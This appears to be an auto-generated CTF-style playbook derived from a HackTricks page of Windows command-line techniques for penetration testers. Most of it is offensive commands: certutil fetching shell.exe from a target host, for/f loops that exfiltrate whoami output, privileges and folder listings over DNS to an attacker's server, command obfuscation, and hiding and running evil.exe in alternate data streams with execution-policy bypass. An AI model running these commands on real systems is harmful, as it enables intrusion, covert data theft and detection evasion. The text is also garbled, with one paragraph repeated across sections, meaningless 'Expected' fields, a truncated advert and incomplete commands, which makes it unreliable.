# Basic Win CMD for Pentesters

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-75C323FE07E42EE6`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/basic-cmd-for-pentesters.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/basic-cmd-for-pentesters.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Some env variables to highlight: COMPUTERNAME: Name of the computer TEMP/TMP: Temp folder USERNAME: Your username HOMEPATH/USERPROFILE: Home directory windir: C:\Windows OS:Windos OS LOGONSERVER: Name of domain controller USERDNSDOMAIN: Domain name to use with DNS USERDOMAIN: Name of the domain

## Concept

Some env variables to highlight: COMPUTERNAME: Name of the computer TEMP/TMP: Temp folder USERNAME: Your username HOMEPATH/USERPROFILE: Home directory windir: C:\Windows OS:Windos OS LOGONSERVER: Name of domain controller USERDNSDOMAIN: Domain name to use with DNS USERDOMAIN: Name of the domain

## Objective

Reproduce the documented solution for Basic Win CMD for Pentesters and recover the flag.

## Prerequisites

- Some env variables to highlight: COMPUTERNAME: Name of the computer TEMP/TMP: Temp folder USERNAME: Your username HOMEPATH/USERPROFILE: Home directory windir: C:\Windows OS:Windos OS LOGONSERVER: Name of domain controller USERDNSDOMAIN: Domain name to use with DNS USERDOMAIN: Name of the domain

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Environment
- Environment (command 2)
- Download
- DOSfuscation

## Tools

file, tcpdump, git, responder, nslookup

## Phases

### analysis: Environment

Some env variables to highlight: COMPUTERNAME: Name of the computer TEMP/TMP: Temp folder USERNAME: Your username HOMEPATH/USERPROFILE: Home directory windir: C:\Windows OS:Windos OS LOGONSERVER: Name of domain controller USERDNSDOMAIN: Domain name to use with DNS USERDOMAIN: Name of the domain

```bash
set #List all environment variables
```

### analysis: Environment (command 2)

Some env variables to highlight: COMPUTERNAME: Name of the computer TEMP/TMP: Temp folder USERNAME: Your username HOMEPATH/USERPROFILE: Home directory windir: C:\Windows OS:Windos OS LOGONSERVER: Name of domain controller USERDNSDOMAIN: Domain name to use with DNS USERDOMAIN: Name of the domain

```bash
nslookup %LOGONSERVER%.%USERDNSDOMAIN% #DNS request for DC
```

### analysis: Download

Bitsadmin.exe CertReq.exe Certutil.exe Find much more searching for Download in https://lolbas-project.github.io

**Expected:** bitsadmin /create 1 bitsadmin /addfile 1 https://live.sysinternals.com/autoruns.exe c:\data\playfolder\autoruns.exe bitsadmin /RESUME 1 bitsadmin /complete 1
...
CertReq -Post -config https://example.org/ c:\windows\win.ini output.txt
...
certutil.exe -urlcache -split -f "http://{target_ip}:8000/shell.exe" s.exe

### analysis: DOSfuscation

Generates an obfuscated CMD line

```bash
git clone https://github.com/danielbohannon/Invoke-DOSfuscation.git
cd Invoke-DOSfuscation
Import-Module .\Invoke-DOSfuscation.psd1
Invoke-DOSfuscation
help
SET COMMAND type C:\Users\Administrator\Desktop\flag.txt
encoding
```

### analysis: Listen address ACLs

You can listen on http://+:80/Temporary\_Listen\_Addresses/ without being administrator.

```bash
netsh http show urlacl
```

### exploitation: Manual DNS shell

Attacker (Kali) must use one of these 2 options:

```bash
sudo responder -I  #Active
sudo tcpdump -i  -A proto udp and dst port 53 and dst ip  #Passive
```

### analysis: Victim

for /f tokens technique: This allows us to execute commands, get the first X words of each line and send it through DNS to our server You can also redirect the output, and then read it.

```bash
for /f %a in ('whoami') do nslookup %a  #Get whoami
for /f "tokens=2" %a in ('echo word1 word2') do nslookup %a  #Get word2
for /f "tokens=1,2,3" %a in ('dir /B C:\') do nslookup %a.%b.%c  #List folder
for /f "tokens=1,2,3" %a in ('dir /B "C:\Program Files (x86)"') do nslookup %a.%b.%c  #List that folder
for /f "tokens=1,2,3" %a in ('dir /B "C:\Progra~2"') do nslookup %a.%b.%c  #Same as last one
#More complex commands
for /f "tokens=1,2,3,4,5,6,7,8,9" %a in ('whoami /priv ^| findstr /i "enable"') do nslookup %a.%b.%c.%d.%e.%f.%g.%h.%i  #Same as last one
```

**Expected:** output, and then read it.

### analysis: Victim (command 2)

for /f tokens technique: This allows us to execute commands, get the first X words of each line and send it through DNS to our server You can also redirect the output, and then read it.

Documented artifact:
whoami /priv | finstr "Enab" > C:\Users\Public\Documents\out.txt
for /f "tokens=1,2,3,4,5,6,7,8,9" %a in ('type "C:\Users\Public\Documents\out.txt"') do nslookup %a.%b.%c.%d.%e.%f.%g.%h.%i

**Expected:** output, and then read it.

### analysis: Alternate Data Streams CheatSheet (ADS/Alternate Data Stream)

Examples taken from https://gist.github.com/api0cradle/cdd2d0d0ec9abb686f0e89306e277b8f. There are a lot more in there! Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Do you work in a cybersecurity company? Do you want to see your company advertised in HackTricks? or do you want to have access to the latest version of the PEASS or download HackTricks in PDF? Check the SUBSCRIPTION PLANS! Discover The PEASS Family, our collection of exclusive NFTs Get the offici

```bash
## Selected Examples of ADS Operations ##

### Adding Content to ADS ###
# Append executable to a log file as an ADS
type C:\temp\evil.exe > "C:\Program Files (x86)\TeamViewer\TeamViewer12_Logfile.log:evil.exe"
# Download a script directly into an ADS
certutil.exe -urlcache -split -f https://raw.githubusercontent.com/Moriarty2016/git/master/test.ps1 c:\temp:ttt

### Discovering ADS Content ###
# List files and their ADS
dir /R
# Use Sysinternals tool to list ADS of a file
streams.exe 

### Extracting Content from ADS ###
# Extract an executable stored in an ADS
expand c:\ads\file.txt:test.exe c:\temp\evil.exe

### Executing ADS Content ###
# Execute an executable stored in an ADS using WMIC
wmic process call create '"C:\Program Files (x86)\TeamViewer\TeamViewer12_Logfile.log:evil.exe"'
# Execute a script stored in an ADS using PowerShell
powershell -ep bypass - < c:\temp:ttt
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/basic-cmd-for-pentesters.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/basic-cmd-for-pentesters.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
